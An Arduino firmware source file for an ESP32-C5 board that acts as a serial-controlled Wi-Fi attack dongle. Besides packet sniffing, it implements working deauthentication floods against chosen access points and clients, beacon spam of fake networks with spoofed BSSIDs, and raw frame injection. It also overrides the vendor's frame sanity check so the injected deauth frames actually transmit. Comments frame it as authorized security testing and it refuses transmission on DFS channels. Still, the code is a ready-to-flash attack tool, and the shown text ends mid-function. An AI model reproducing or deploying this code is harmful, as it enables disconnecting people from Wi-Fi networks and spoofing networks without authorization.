/* ============================================================================
 * C5 Slave firmware — for an ESP32-C5 USB "Wi-Fi dongle"
 * ============================================================================
 *
 * WHAT THIS FILE DOES, IN PLAIN WORDS
 * -----------------------------------
 * Your ESP32-C5 board has its own Wi-Fi radio built in. This firmware makes
 * it act like a little "helper" (a "slave") that a bigger computer (the
 * M5Stack CardputerZero, running the Flint app) can give simple text
 * commands to over a USB cable, such as:
 *
 *   - "listen on channel 6 and tell me every Wi-Fi packet you hear"
 *   - "send a deauth attack against this network"
 *
 * The ESP32-C5 does the actual radio work and reports back over the same
 * USB cable as plain text lines, one per message. That's it — this chip
 * doesn't decide *what* to do by itself; it just waits for commands.
 *
 * WHY THIS EXISTS
 * ----------------
 * Flint (the CardputerZero app) normally needs a USB Wi-Fi adapter chip
 * that Linux already has a built-in driver for (two examples: MT7612U,
 * AR9271). An ESP32-C5 dongle is NOT one of those — Linux doesn't know how
 * to talk to it as a Wi-Fi card at all. Instead it shows up as a plain USB
 * serial port (the same kind of connection you already use with PlatformIO
 * to flash your other ESP32 boards). This firmware is what lets Flint talk
 * to it over that serial connection instead.
 *
 * This file is the FIRST half of the project (the firmware that runs ON the
 * ESP32-C5). The SECOND half — teaching the Flint app itself to send these
 * commands — is separate, not-yet-written work; see docs/PROTOCOL.md, which
 * documents this firmware's command language so that second half can be
 * built against it.
 *
 * THE COMMAND LANGUAGE (full details in docs/PROTOCOL.md)
 * ---------------------------------------------------------
 * You send one line of plain text at a time, ending with a newline. Think
 * of it like typing a short word and pressing Enter. The commands are:
 *
 *   PING                        -> replies "PONG C5SLAVE v1"
 *   STATUS                      -> replies one line with chip MAC, current
 *                                   band + channel, and whether it's sniffing
 *   CH <channel>                -> switch the radio to that Wi-Fi channel —
 *                                   either a 2.4GHz channel (1-13) or a real
 *                                   5GHz channel number (36, 40, 44, 48, 149,
 *                                   153, 157, 161, 165, or one of the "DFS"
 *                                   channels 52-144). Switching between
 *                                   2.4GHz and 5GHz happens automatically,
 *                                   just by asking for a channel in that band
 *                                   — there's no separate "switch band" step.
 *   SNIFF 1                     -> start listening to every Wi-Fi packet
 *   SNIFF 0                     -> stop listening
 *   DEAUTH <bssid> <client> [n] -> send n (default 10) deauth frames between
 *                                  the access point and client MAC addresses
 *                                  given (both written like aa:bb:cc:dd:ee:ff).
 *                                  A count of exactly 0 means "keep sending
 *                                  until told to stop" instead of a fixed
 *                                  amount — replies "OK DEAUTH START" right
 *                                  away, then a running-total line
 *                                  ("DEAUTH <n>") about once a second, until
 *                                  a STOP command arrives.
 *   BSPAM <count>               -> beacon spam: the firmware then reads the
 *                                  next <count> lines as SSID names (one per
 *                                  line), gives each its own random BSSID, and
 *                                  broadcasts a fake-network beacon for each in
 *                                  turn, hopping across the 2.4GHz channels,
 *                                  until a STOP arrives. Replies "OK BSPAM
 *                                  READY", then "OK BSPAM GO <n>" once all the
 *                                  names are in, then a running total
 *                                  ("BEACON <n>") about once a second.
 *   STOP                         -> cancels a continuous DEAUTH or BSPAM above
 *   TX <hexbytes>                -> transmit one raw frame you built yourself
 *
 * A note on 5GHz "DFS" channels (52-144): this chip can LISTEN there just
 * fine, but this firmware refuses DEAUTH and TX while tuned to one of them.
 * Real Wi-Fi radios are legally required to check for nearby radar first
 * before transmitting on those channels, and this chip doesn't have that
 * radar-detection capability — so rather than transmit somewhere it
 * shouldn't, it simply won't.
 *
 * While SNIFF is on, every packet the radio hears is reported as its own
 * line, formatted like:
 *
 *   PKT <channel> <rssi> <length> <hex bytes of the raw packet>
 *
 * (You don't need to understand "hex bytes" to use this — it's just the
 * exact packet, written out so it can travel safely as plain text.)
 */

#include <Arduino.h>
#include <WiFi.h>
#include <cstdlib>   // strtol(), used by cmd_tx() to decode hex bytes
#include "esp_wifi.h"
#include "esp_random.h"   // esp_random(), used to pick spoofed BSSIDs for BSPAM
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"

// ---------------------------------------------------------------------------
// ieee80211_raw_frame_sanity_check override
// ---------------------------------------------------------------------------
// Recent ESP-IDF / Arduino-ESP32 cores gate esp_wifi_80211_tx() (used by both
// cmd_tx() and send_deauth_frame() below) behind this internal function,
// which otherwise rejects injected deauth/disassoc management frames outright
// — the call returns as if it worked, but nothing is actually transmitted.
// Returning 0 ("passes the check") is the same fix other ESP32 Wi-Fi-attack
// firmware (Bruce, Evil-M5Project, GhostESP) uses to make injection actually
// work on the ESP32 family. Without this override, DEAUTH and TX would
// silently do nothing on real hardware.
//
// NOTE (ESP32-C5): on the C5, the chip's own libnet80211.a now defines this
// same symbol as a *strong* symbol, so simply defining our own here makes the
// linker fail with "multiple definition of ieee80211_raw_frame_sanity_check".
// The fix is the linker flag `-Wl,--allow-multiple-definition` in
// platformio.ini: with it, the linker keeps the FIRST definition it sees,
// which is this file's (object files are linked before the archive libs), so
// our return-0 version is the one that actually runs. See platformio.ini.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) {
    return 0;
}

// ---------------------------------------------------------------------------
// Tunable limits — safe starting points. Raise/lower later if needed.
// ---------------------------------------------------------------------------

// How many captured packets we're willing to hold in memory at once while
// waiting for the Serial port to catch up. If the queue fills up (because
// packets are arriving faster than USB can send them), we just drop the
// newest ones rather than crash or freeze.
static const int PACKET_QUEUE_LEN = 32;

// A Wi-Fi packet can be up to ~2346 bytes, but almost everything interesting
// for monitoring (beacons, probes, deauth, most data frames) fits well under
// this. Anything longer gets cut off at this length rather than skipped
// entirely, so you still see the start of it.
static const int MAX_CAPTURED_BYTES = 400;

static const uint32_t SERIAL_BAUD = 921600;
// Bump this on every firmware change you re-flash, so PING/STATUS (and
// Flint's own Monitor screen, which shows this) can confirm the new build
// actually made it onto the chip — same reason the Flint app itself shows
// its own version number.
static const char *FW_VERSION = "4";

// ---------------------------------------------------------------------------
// State
// ---------------------------------------------------------------------------

static volatile bool g_sniffing = false;
static volatile uint8_t g_channel = 1;

// Which Wi-Fi band the radio is currently configured for (2.4GHz vs 5GHz).
// The ESP32-C5's radio can only do ONE band at a time — switching bands is
// a separate step (esp_wifi_set_band_mode()) from picking a channel within
// that band (esp_wifi_set_channel()), and cmd_channel() below does both
// together so the rest of the protocol doesn't need a separate "BAND"
// command: you just ask for a channel number and the right band follows.
enum class WifiBand { Band2G, Band5G };
static WifiBand g_band = WifiBand::Band2G;

// Continuous DEAUTH state. "DEAUTH <bssid> <client> 0" (count explicitly
// zero) means "keep going until a STOP command arrives", instead of the
// normal finite-count behavior (send N frame-pairs, then reply once). This
// mirrors the Cardlab-v2 C5 slave's DEAUTH5/KICK5 commands, which run the
// same way (continuous, with a running-total heartbeat, stopped by STOP) —
// unlike flint's own finite-count DEAUTH, Cardlab's firmware has no
// "send exactly N and stop" mode at all, so "count 0" is how this firmware
// offers that style of attack through the one DEAUTH command instead of
// adding separate DEAUTH5/KICK5 commands that would do the same thing.
static volatile bool g_deauth_running = false;
static uint8_t g_deauth_bssid[6];
static uint8_t g_deauth_client[6];
static volatile uint32_t g_deauth_sent = 0;
static uint32_t g_deauth_last_report_ms = 0;

// Continuous beacon-spam state. "BSPAM <count>" starts it: the firmware then
// reads the next <count> lines as SSID names (one per line), gives each its
// own random BSSID, and injects a beacon for each in turn, round-robin across
// the 2.4GHz channels below, until a STOP arrives. A running total is reported
// as "BEACON <n>" about once a second. This mirrors the Cardlab-v2 C5 slave's
// BSPAM5 command — there it was a 5GHz-only helper running alongside the
// Cardputer's own 2.4GHz radio; here the C5 is the only radio flint has for
// this, so it spams the 2.4GHz band (where clients scan and there are no DFS
// transmit restrictions) instead.
static constexpr int MAX_BSPAM_NAMES = 64;
static char g_bspam_names[MAX_BSPAM_NAMES][33];
static uint8_t g_bspam_macs[MAX_BSPAM_NAMES][6];
static volatile bool g_bspam_loading = false;  // collecting SSID lines
static volatile bool g_bspam_running = false;   // injecting beacons
static int g_bspam_n = 0, g_bspam_expected = 0, g_bspam_pos = 0;
static uint32_t g_bspam_sent = 0;
static uint32_t g_bspam_last_report_ms = 0, g_bspam_last_hop_ms = 0;
static int g_bspam_chan_idx = 0;
// 2.4GHz non-overlapping channels — enough that a client scanning any part of
// the band sees the fake networks, without the overhead of hopping all 13.
static const uint8_t BSPAM_CHANNELS[] = {1, 6, 11};

// ---------------------------------------------------------------------------
// Channel table
// ---------------------------------------------------------------------------
//
// 2.4GHz: plain channels 1-13 (channel 14, Japan-only, is left out — this
// firmware has no country-code handling to gate it correctly).
//
// 5GHz: only the channel numbers Wi-Fi actually uses (36, 40, 44...), not
// every integer up to 165 — an arbitrary 5GHz "channel 70" isn't a real
// channel and esp_wifi_set_channel() would just fail on it anyway, so this
// firmware checks against the real list up front and gives a clearer error.
//
// DFS ("Dynamic Frequency Selection") channels are the chunk of the 5GHz
// band (52-144) that's shared with weather and military radar. Real Wi-Fi
// gear is legally required to run a radar check ("CAC", 1-10+ minutes)
// before transmitting on one, and to stop immediately if radar shows up —
// and the ESP32-C5 does not implement this (Espressif's own docs say it
// "supports only passive radar detection" and "cannot operate as a DFS
// SoftAP"). So: this firmware will happily *listen* (SNIFF) on a DFS
// channel just fine — passive listening isn't what DFS rules restrict — but
// refuses to *transmit* on one (DEAUTH, TX), since this chip has no way to
// do that legally/safely. Channel 165, a non-DFS channel right at the top of
// the band, intentionally stays allowed for transmit.
static const uint8_t NON_DFS_5G_CHANNELS[] = {36, 40, 44, 48, 149, 153, 157, 161, 165};
static const uint8_t DFS_5G_CHANNELS[] = {
    52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144
};

static bool is_in(const uint8_t *table, size_t len, uint8_t ch) {
    for (size_t i = 0; i < len; i++) {
        if (table[i] == ch) return true;
    }
    return false;
}

static bool is_dfs_channel(uint8_t ch) {
    return is_in(DFS_5G_CHANNELS, sizeof(DFS_5G_CHANNELS), ch);
}

static bool is_valid_channel(uint8_t ch, WifiBand *band_out) {
    if (ch >= 1 && ch <= 13) {
        *band_out = WifiBand::Band2G;
        return true;
    }
    if (is_in(NON_DFS_5G_CHANNELS, sizeof(NON_DFS_5G_CHANNELS), ch) || is_dfs_channel(ch)) {
        *band_out = WifiBand::Band5G;
        return true;
    }
    return false;
}

struct CapturedPacket {
    uint8_t channel;
    int8_t rssi;
    uint16_t len;              // how many bytes of `data` are valid
    uint8_t data[MAX_CAPTURED_BYTES];
};

static QueueHandle_t g_packet_queue = nullptr;

// ---------------------------------------------------------------------------
// Small helpers
// ---------------------------------------------------------------------------

static void print_hex(const uint8_t *buf, size_t len) {
    static const char *hexchars = "0123456789abcdef";
    for (size_t i = 0; i < len; i++) {
        Serial.write(hexchars[(buf[i] >> 4) & 0xF]);
        Serial.write(hexchars[buf[i] & 0xF]);
    }
}

// Parses "aa:bb:cc:dd:ee:ff" (case-insensitive) into 6 raw bytes.
// Returns true on success.
static bool parse_mac(const String &text, uint8_t out[6]) {
    int values[6];
    int n = sscanf(
        text.c_str(),
        "%x:%x:%x:%x:%x:%x",
        &values[0], &values[1], &values[2], &values[3], &values[4], &values[5]
    );
    if (n != 6) return false;
    for (int i = 0; i < 6; i++) {
        if (values[i] < 0 || values[i] > 0xFF) return false;
        out[i] = (uint8_t)values[i];
    }
    return true;
}

// ---------------------------------------------------------------------------
// Promiscuous-mode packet callback
// ---------------------------------------------------------------------------
// The Wi-Fi driver calls this once for every packet it hears, from its own
// internal task. We must be FAST and not do anything blocking here (no
// Serial.print!) — we just copy the packet into a queue and let loop()
// print it on its own schedule. If the queue is full we silently drop the
// packet instead of waiting, so a burst of traffic can never freeze the
// radio.
static void IRAM_ATTR sniffer_callback(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!g_sniffing || g_packet_queue == nullptr) return;
    if (type == WIFI_PKT_MISC) return;  // not a real 802.11 frame

    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;

    CapturedPacket item;
    item.channel = pkt->rx_ctrl.channel;
    item.rssi = pkt->rx_ctrl.rssi;
    uint16_t full_len = pkt->rx_ctrl.sig_len;
    item.len = full_len > MAX_CAPTURED_BYTES ? MAX_CAPTURED_BYTES : full_len;
    memcpy(item.data, pkt->payload, item.len);

    // Non-blocking: if the queue is already full, this just fails and we
    // drop the packet rather than stalling the Wi-Fi driver's own task.
    xQueueSend(g_packet_queue, &item, 0);
}

// ---------------------------------------------------------------------------
// Deauth frames
// ---------------------------------------------------------------------------
// A deauth frame is a standard (unencrypted, by design in old-style Wi-Fi)
// management frame that tells a device "you are no longer connected". It's
// used in authorized security testing to check whether a network properly
// defends against this (modern "Protected Management Frames" / 802.11w
// should block it — that's exactly the kind of thing this tool is for
// checking).
//
// We send it two ways: once pretending to be the access point talking to
// the client, and once pretending to be the client talking to the access
// point, since either direction can knock the connection down depending on
// the hardware involved.
static void send_deauth_frame(const uint8_t dest[6], const uint8_t src[6], const uint8_t bssid[6]) {
    uint8_t frame[26] = {
        0xC0, 0x00,             // Frame Control: management frame, subtype "deauthentication"
        0x00, 0x00,             // Duration (left at 0; the radio fills in what it needs)
        0, 0, 0, 0, 0, 0,       // Address 1: destination
        0, 0, 0, 0, 0, 0,       // Address 2: source
        0, 0, 0, 0, 0, 0,       // Address 3: BSSID (the access point's own address)
        0x00, 0x00,             // Sequence/fragment number (radio fills this in)
        0x07, 0x00,             // Reason code 7: "class 3 frame from a non-associated station"
    };
    memcpy(frame + 4, dest, 6);
    memcpy(frame + 10, src, 6);
    memcpy(frame + 16, bssid, 6);

    esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
}

static void run_deauth(const uint8_t bssid[6], const uint8_t client[6], int count) {
    for (int i = 0; i < count; i++) {
        send_deauth_frame(client, bssid, bssid);  // "AP" telling the client to disconnect
        send_deauth_frame(bssid, client, bssid);  // "client" telling the AP to disconnect
        delay(5);
    }
}

// A random MAC for a spoofed BSSID: locally-administered (bit 1 set) and
// unicast (bit 0 clear) in the first byte, so it never collides with a real
// vendor-assigned address. Used to give each fake beacon its own distinct
// network so they show up as separate entries in a scan list.
static void rand_mac(uint8_t out[6]) {
    uint32_t r0 = esp_random();
    uint32_t r1 = esp_random();
    out[0] = (uint8_t)((r0 & 0xFE) | 0x02);
    out[1] = (uint8_t)(r0 >> 8);
    out[2] = (uint8_t)(r0 >> 16);
    out[3] = (uint8_t)(r0 >> 24);
    out[4] = (uint8_t)(r1);
    out[5] = (uint8_t)(r1 >> 8);
}

// Build one 802.11 beacon frame advertising `ssid` from `bssid` on `ch`.
// Same fixed shape every real AP sends: management/beacon type (0x80),
// broadcast destination, the fixed-parameter block (timestamp, 100 TU
// interval, ESS capability), then the SSID, supported-rates and DS-parameter
// (current channel) information elements. Returns the frame length. Mirrors
// the Cardlab-v2 C5 slave's buildBeacon5().
static uint16_t build_beacon(uint8_t *out, const uint8_t bssid[6],
                             const char *ssid, uint8_t ch) {
    uint16_t n = 0;
    out[n++] = 0x80; out[n++] = 0x00; out[n++] = 0x00; out[n++] = 0x00;
    for (int i = 0; i < 6; i++) out[n++] = 0xFF;   // addr1: broadcast
    memcpy(out + n, bssid, 6); n += 6;             // addr2: BSSID
    memcpy(out + n, bssid, 6); n += 6;             // addr3: BSSID
    out[n++] = 0x00; out[n++] = 0x00;              // sequence (radio fills in)
    for (int i = 0; i < 8; i++) out[n++] = 0x00;   // timestamp
    out[n++] = 0x64; out[n++] = 0x00;              // beacon interval: 100 TU
    out[n++] = 0x01; out[n++] = 0x04;              // capability info: ESS
    uint8_t sl = (uint8_t)strlen(ssid);
    if (sl > 32) sl = 32;
    out[n++] = 0x00; out[n++] = sl;                // SSID element
    memcpy(out + n, ssid, sl); n += sl;
    out[n++] = 0x01; out[n++] = 0x08;              // supported rates element
    out[n++] = 0x82; out[n++] = 0x84; out[n++] = 0x8B; out[n++] = 0x96;
    out[n++] = 0x24; out[n++] = 0x30; out[n++] = 0x48; out[n++] = 0x6C;
    out[n++] = 0x03; out[n++] = 0x01; out[n++] = ch;  // DS parameter: channel
    return n;
}

// ---------------------------------------------------------------------------
// Command handling
// ---------------------------------------------------------------------------

static void cmd_ping() {
    Serial.println("PONG C5SLAVE v" + String(FW_VERSION));
}

static void cmd_status() {
    uint8_t mac[6];
    WiFi.macAddress(mac);
    char mac_str[18];
    snprintf(mac_str, sizeof(mac_str), "%02x:%02x:%02x:%02x:%02x:%02x",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    const char *band_str = (g_band == WifiBand::Band5G) ? "5G" : "2G";
    Serial.printf(
        "STATUS chip=ESP32-C5 mac=%s band=%s channel=%u dfs=%d sniffing=%d uptime_ms=%lu\n",
        mac_str, band_str, (unsigned)g_channel, is_dfs_channel(g_channel) ? 1 : 0,
        g_sniffing ? 1 : 0, (unsigned long)millis()
    );
}

static void cmd_channel(const String &arg) {
    int ch_in = arg.toInt();
    if (ch_in < 0 || ch_in > 255) {
        Serial.println("ERR usage: CH <channel>");
        return;
    }
    uint8_t ch = (uint8_t)ch_in;
    WifiBand band;
    if (!is_valid_channel(ch, &band)) {
        Serial.println(
            "ERR not a real Wi-Fi channel — want 1-13 (2.4GHz) or one of "
            "36/40/44/48/52/56/60/64/100/104/108/112/116/120/124/128/132/136/140/144/149/153/157/161/165 (5GHz)"
        );
        return;
    }

    // Only touch the band mode when it's actually changing — band switches
    // are the slower, more disruptive step (they reset the PHY), so a
    // same-band channel hop (the common case while sweeping) skips it.
    if (band != g_band) {
        wifi_band_mode_t mode = (band == WifiBand::Band5G)
            ? WIFI_BAND_MODE_5G_ONLY
            : WIFI_BAND_MODE_2G_ONLY;
        esp_err_t band_err = esp_wifi_set_band_mode(mode);
        if (band_err != ESP_OK) {
            Serial.printf("ERR esp_wifi_set_band_mode failed (%d)\n", (int)band_err);
            return;
        }
    }

    esp_err_t err = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
        Serial.printf("ERR esp_wifi_set_channel failed (%d)\n", (int)err);
        return;
    }
    g_band = band;
    g_channel = ch;
    Serial.printf("OK CH %d\n", (int)ch);
}

// Shared guard for the two commands that transmit (DEAUTH, TX): refuses to
// key up the radio on a DFS channel. See the DFS comment by the channel
// tables above for why — this chip has no real radar-avoidance logic, so
// transmitting there isn't something this firmware can do responsibly.
static bool refuse_tx_on_dfs() {
    if (is_dfs_channel(g_channel)) {
        Serial.printf(
            "ERR refusing to transmit on DFS channel %u — switch to a non-DFS "
            "channel first (see STATUS/CH)\n",
            (unsigned)g_channel
        );
        return true;
    }
    return false;
}

static void cmd_sniff(const String &arg) {
    bool on = arg.toInt() != 0;
    esp_wifi_set_promiscuous(on);
    g_sniffing = on;
    Serial.printf("OK SNIFF %d\n", on ? 1 : 0);
}

static void cmd_deauth(const String &args) {
    // args looks like: "aa:bb:cc:dd:ee:ff 11:22:33:44:55:66 20"
    int first_space = args.indexOf(' ');
    if (first_space < 0) {
        Serial.println("ERR usage: DEAUTH <bssid> <client> [count]");
        return;
    }
    String bssid_s = args.substring(0, first_space);
    String rest = args.substring(first_space + 1);
    rest.trim();

    int second_space = rest.indexOf(' ');
    String client_s = second_space < 0 ? rest : rest.substring(0, second_space);
    int count = 10;
    bool count_given = false;
    if (second_space >= 0) {
        String count_s = rest.substring(second_space + 1);
        count_s.trim();
        if (count_s.length() > 0) {
            count = count_s.toInt();
            count_given = true;
        }
    }
    // An explicit "0" means continuous mode (see g_deauth_running above);
    // any other non-positive or too-large value is just a mistake, and
    // falls back to the same default-of-10 the old firmware always used.
    bool continuous = count_given && count == 0;
    if (!continuous && (count <= 0 || count > 200)) count = 10;

    uint8_t bssid[6], client[6];
    if (!parse_mac(bssid_s, bssid) || !parse_mac(client_s, client)) {
        Serial.println("ERR could not read one of the MAC addresses (want aa:bb:cc:dd:ee:ff)");
        return;
    }
    if (refuse_tx_on_dfs()) return;

    if (continuous) {
        if (g_deauth_running) {
            Serial.println("ERR a continuous DEAUTH is already running — send STOP first");
            return;
        }
        memcpy(g_deauth_bssid, bssid, 6);
        memcpy(g_deauth_client, client, 6);
        g_deauth_sent = 0;
        g_deauth_last_report_ms = millis();
        g_deauth_running = true;
        Serial.println("OK DEAUTH START");
        return;
    }

    run_deauth(bssid, client, count);
    Serial.printf("OK DEAUTH %d\n", count);
}

// STOP — cancels whatever continuous/background operation is running (right
// now, just a continuous DEAUTH; a natural place to add more later, e.g. a
// future KARMA/beacon-spam mode) and always replies OK, even if nothing was
// actually running — mirrors Cardlab-v2's STOP, which works the same way
// "from any mode".
static void cmd_stop() {
    g_deauth_running = false;
    g_bspam_running = false;
    g_bspam_loading = false;
    Serial.println("OK STOP");
}

// BSPAM <count> — start beacon spam. The firmware replies "OK BSPAM READY" and
// then reads the next <count> lines as SSID names (see bspam_add_name() /
// handle_line()); once they're all in it begins injecting and replies
// "OK BSPAM GO <n>". Refuses if another transmit op is already running.
static void cmd_bspam(const String &arg) {
    int count = arg.toInt();
    if (count <= 0 || count > MAX_BSPAM_NAMES) {
        Serial.printf("ERR usage: BSPAM <count> (1-%d)\n", MAX_BSPAM_NAMES);
        return;
    }
    if (g_deauth_running || g_bspam_running || g_bspam_loading) {
        Serial.println("ERR another transmit op is running — send STOP first");
        return;
    }
    g_bspam_n = 0;
    g_bspam_expected = count;
    g_bspam_loading = true;
    Serial.println("OK BSPAM READY");
}

// Called from handle_line() for each SSID line while a BSPAM load is in
// progress. Stores the name with a fresh random BSSID; when the expected count
// is reached, switches the radio to 2.4GHz, starts the injection loop (see
// loop()), and replies "OK BSPAM GO <n>".
static void bspam_add_name(const String &name) {
    if (g_bspam_n < MAX_BSPAM_NAMES && g_bspam_n < g_bspam_expected) {
        snprintf(g_bspam_names[g_bspam_n], sizeof(g_bspam_names[g_bspam_n]), "%s", name.c_str());
        rand_mac(g_bspam_macs[g_bspam_n]);
        g_bspam_n++;
    }
    if (g_bspam_n < g_bspam_expected) return;

    // All names in — begin injecting. Beacon spam always runs on 2.4GHz, so
    // switch the band if a prior CH command left us on 5GHz.
    g_bspam_loading = false;
    if (g_band != WifiBand::Band2G) {
        esp_wifi_set_band_mode(WIFI_BAND_MODE_2G_ONLY);
        g_band = WifiBand::Band2G;
    }
    g_bspam_pos = 0;
    g_bspam_sent = 0;
    g_bspam_chan_idx = 0;
    g_channel = BSPAM_CHANNELS[0];
    esp_wifi_set_channel(g_channel, WIFI_SECOND_CHAN_NONE);
    uint32_t now = millis();
    g_bspam_last_hop_ms = now;
    g_bspam_last_report_ms = now;
    g_bspam_running = true;
    Serial.printf("OK BSPAM GO %d\n", g_bspam_n);
}

// TX <hex> — transmit one raw 802.11 frame, given as hex bytes, with no
// RadioTap wrapper (just the real frame: header + body + FCS placeholder).
// This is the generic counterpart to DEAUTH above: DEAUTH only knows how to
// build one specific frame shape, but the host (Flint) already has code
// that builds other attack frames itself (e.g. forcing an EAPOL handshake
// restart) for the USB-dongle path — TX lets it send those same bytes over
// this serial link instead of re-implementing frame-building in firmware.
static void cmd_tx(const String &arg) {
    String hex = arg;
    hex.trim();
    size_t n = hex.length();
    if (n == 0 || (n % 2) != 0) {
        Serial.println("ERR usage: TX <even-length-hex-bytes>");
        return;
    }
    size_t frame_len = n / 2;
    if (frame_len < 10 || frame_len > 400) {
        // Shorter than the smallest real 802.11 header, or bigger than this
        // firmware's own packet buffer (see CapturedPacket.data[400] above)
        // — refuse rather than overrun anything.
        Serial.println("ERR frame length out of range (10-400 bytes)");
        return;
    }
    if (refuse_tx_on_dfs()) return;

    static uint8_t frame[400];
    for (size_t i = 0; i < frame_len; i++) {
        // Two hex digits per byte; a bad digit makes strtol stop early and
        // read as 0, which is safe (just a wrong byte) rather than unsafe.
        char byte_str[3] = { hex[i * 2], hex[i * 2 + 1], '\0' };
        frame[i] = (uint8_t)strtol(byte_str, nullptr, 16);
    }

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)frame_len, false);
    if (err != ESP_OK) {
        Serial.printf("ERR esp_wifi_80211_tx failed (%d)\n", (int)err);
        return;
    }
    Serial.printf("OK TX %u\n", (unsigned)frame_len);
}

static void handle_line(String line) {
    line.trim();
    if (line.length() == 0) return;

    // While a BSPAM load is in progress, every line is an SSID name — except
    // STOP, which aborts the load from any state. (The host streams all the
    // names immediately after "OK BSPAM READY", so there is no window for a
    // real network literally named "STOP" to matter here.)
    if (g_bspam_loading) {
        String up = line;
        up.toUpperCase();
        if (up == "STOP") { cmd_stop(); return; }
        bspam_add_name(line);
        return;
    }

    int space = line.indexOf(' ');
    String cmd = space < 0 ? line : line.substring(0, space);
    String arg = space < 0 ? String("") : line.substring(space + 1);
    cmd.toUpperCase();

    if (cmd == "PING") {
        cmd_ping();
    } else if (cmd == "STATUS") {
        cmd_status();
    } else if (cmd == "CH") {
        cmd_channel(arg);
    } else if (cmd == "SNIFF") {
        cmd_sniff(arg);
    } else if (cmd == "DEAUTH") {
        cmd_deauth(arg);
    } else if (cmd == "TX") {
        cmd_tx(arg);
    } else if (cmd == "BSPAM") {
        cmd_bspam(arg);
    } else if (cmd == "STOP") {
        cmd_stop();
    } else {
        Serial.println("ERR unknown command: " + cmd);
    }
}

// ---------------------------------------------------------------------------
// Arduino entry points
// ---------------------------------------------------------------------------

void setup() {
    Serial.begin(SERIAL_BAUD);
    delay(300);  // give the USB serial a moment to come up

    g_packet_queue = xQueueCreate(PACKET_QUEUE_LEN, sizeof(CapturedPacket));

    // We need the Wi-Fi driver running (station mode, but not actually
    // connected to anything) before promiscuous mode or packet injection
    // will work.
    WiFi.persistent(false);   // don't wear the flash with settings we never reuse
    WiFi.mode(WIFI_MODE_STA);
    WiFi.disconnect();

    // Station-mode power save (the default) periodically powers the
    // receiver down between beacon intervals — fine for a phone saving
    // battery, fatal for a radio that's supposed to be listening to
    // everything. Without this, promiscuous capture can run for a long
    // time and genuinely hear almost nothing, which looks exactly like a
    // capture bug instead of a power-save setting.
    esp_wifi_set_ps(WIFI_PS_NONE);

    // g_band starts as Band2G (see its declaration above); say so to the
    // radio explicitly rather than assuming that's already the chip's
    // default state. cmd_channel() only touches the band mode when asked
    // to actually switch bands (band != g_band), so the very first CH
    // command on this chip's default band would otherwise skip setting a
    // band mode at all.
    esp_err_t band_err = esp_wifi_set_band_mode(WIFI_BAND_MODE_2G_ONLY);
    Serial.printf("initial band mode 2G_ONLY: %s\n",
                  band_err == ESP_OK ? "OK" : esp_err_to_name(band_err));

    esp_wifi_set_promiscuous_rx_cb(&sniffer_callback);
    esp_err_t ch_err = esp_wifi_set_channel(g_channel, WIFI_SECOND_CHAN_NONE);
    if (ch_err != ESP_OK) {
        Serial.printf("initial esp_wifi_set_channel failed: %s\n", esp_err_to_name(ch_err));
    }

    Serial.println("READY C5SLAVE v" + String(FW_VERSION));
}

void loop() {
    // 1) Read one command line from the host, if one has fully arrived.
    static String incoming;
    while (Serial.available() > 0) {
        char c = (char)Serial.read();
        if (c == '\n') {
            handle_line(incoming);
            incoming = "";
        } else if (c != '\r') {
            incoming += c;
            if (incoming.length() > 256) incoming = "";  // guard against junk/noise
        }
    }

    // 2) Drain any captured packets waiting to be reported.
    CapturedPacket pkt;
    int drained = 0;
    while (drained < 8 && xQueueReceive(g_packet_queue, &pkt, 0) == pdTRUE) {
        Serial.printf("PKT %u %d %u ", (unsigned)pkt.channel, (int)pkt.rssi, (unsigned)pkt.len);
        print_hex(pkt.data, pkt.len);
        Serial.write('\n');
        drained++;
    }

    // 3) Service a continuous DEAUTH flood, if one is running (see
    // g_deauth_running / cmd_deauth's "count 0" handling above). Paced with
    // millis() rather than a blocking delay(), so loop() keeps reading
    // serial the whole time — otherwise a STOP command (or any other) sent
    // while this is running would have to wait for a delay() to finish
    // instead of being handled on the very next pass through step 1 above.
    if (g_deauth_running) {
        static uint32_t last_frame_ms = 0;
        uint32_t now = millis();
        if (now - last_frame_ms >= 5) {
            // Same two-directions-at-once approach as run_deauth() above.
            send_deauth_frame(g_deauth_client, g_deauth_bssid, g_deauth_bssid);
            send_deauth_frame(g_deauth_bssid, g_deauth_client, g_deauth_bssid);
            g_deauth_sent++;
            last_frame_ms = now;
        }
        if (now - g_deauth_last_report_ms >= 1000) {
            Serial.printf("DEAUTH %u\n", (unsigned)g_deauth_sent);
            g_deauth_last_report_ms = now;
        }
    }

    // 4) Service beacon spam, if running (see cmd_bspam / bspam_add_name).
    // Same millis()-paced, non-blocking style as the DEAUTH flood above so a
    // STOP (or any command) is still handled promptly. One beacon per tick,
    // round-robin across the loaded SSIDs; the current channel rotates across
    // BSPAM_CHANNELS every 400ms so the fake networks appear band-wide.
    if (g_bspam_running && g_bspam_n > 0) {
        static uint32_t bspam_last_frame_ms = 0;
        uint32_t now = millis();
        // Pace sends a few ms apart: esp_wifi_80211_tx() returns ESP_ERR_NO_MEM
        // once the driver's small TX-buffer pool fills, so firing with no gap
        // just wastes cycles on failures.
        if (now - bspam_last_frame_ms >= 3) {
            static uint8_t frame[128];
            uint16_t len = build_beacon(frame, g_bspam_macs[g_bspam_pos],
                                        g_bspam_names[g_bspam_pos],
                                        BSPAM_CHANNELS[g_bspam_chan_idx]);
            esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
            g_bspam_sent++;
            g_bspam_pos = (g_bspam_pos + 1) % g_bspam_n;
            bspam_last_frame_ms = now;
        }
        if (now - g_bspam_last_hop_ms >= 400) {
            g_bspam_chan_idx = (g_bspam_chan_idx + 1) % (int)(sizeof(BSPAM_CHANNELS));
            g_channel = BSPAM_CHANNELS[g_bspam_chan_idx];
            esp_wifi_set_channel(g_channel, WIFI_SECOND_CHAN_NONE);
            g_bspam_last_hop_ms = now;
        }
        if (now - g_bspam_last_report_ms >= 1000) {
            Serial.printf("BEACON %u\n", (unsigned)g_bspam_sent);
            g_bspam_last_report_ms = now;
        }
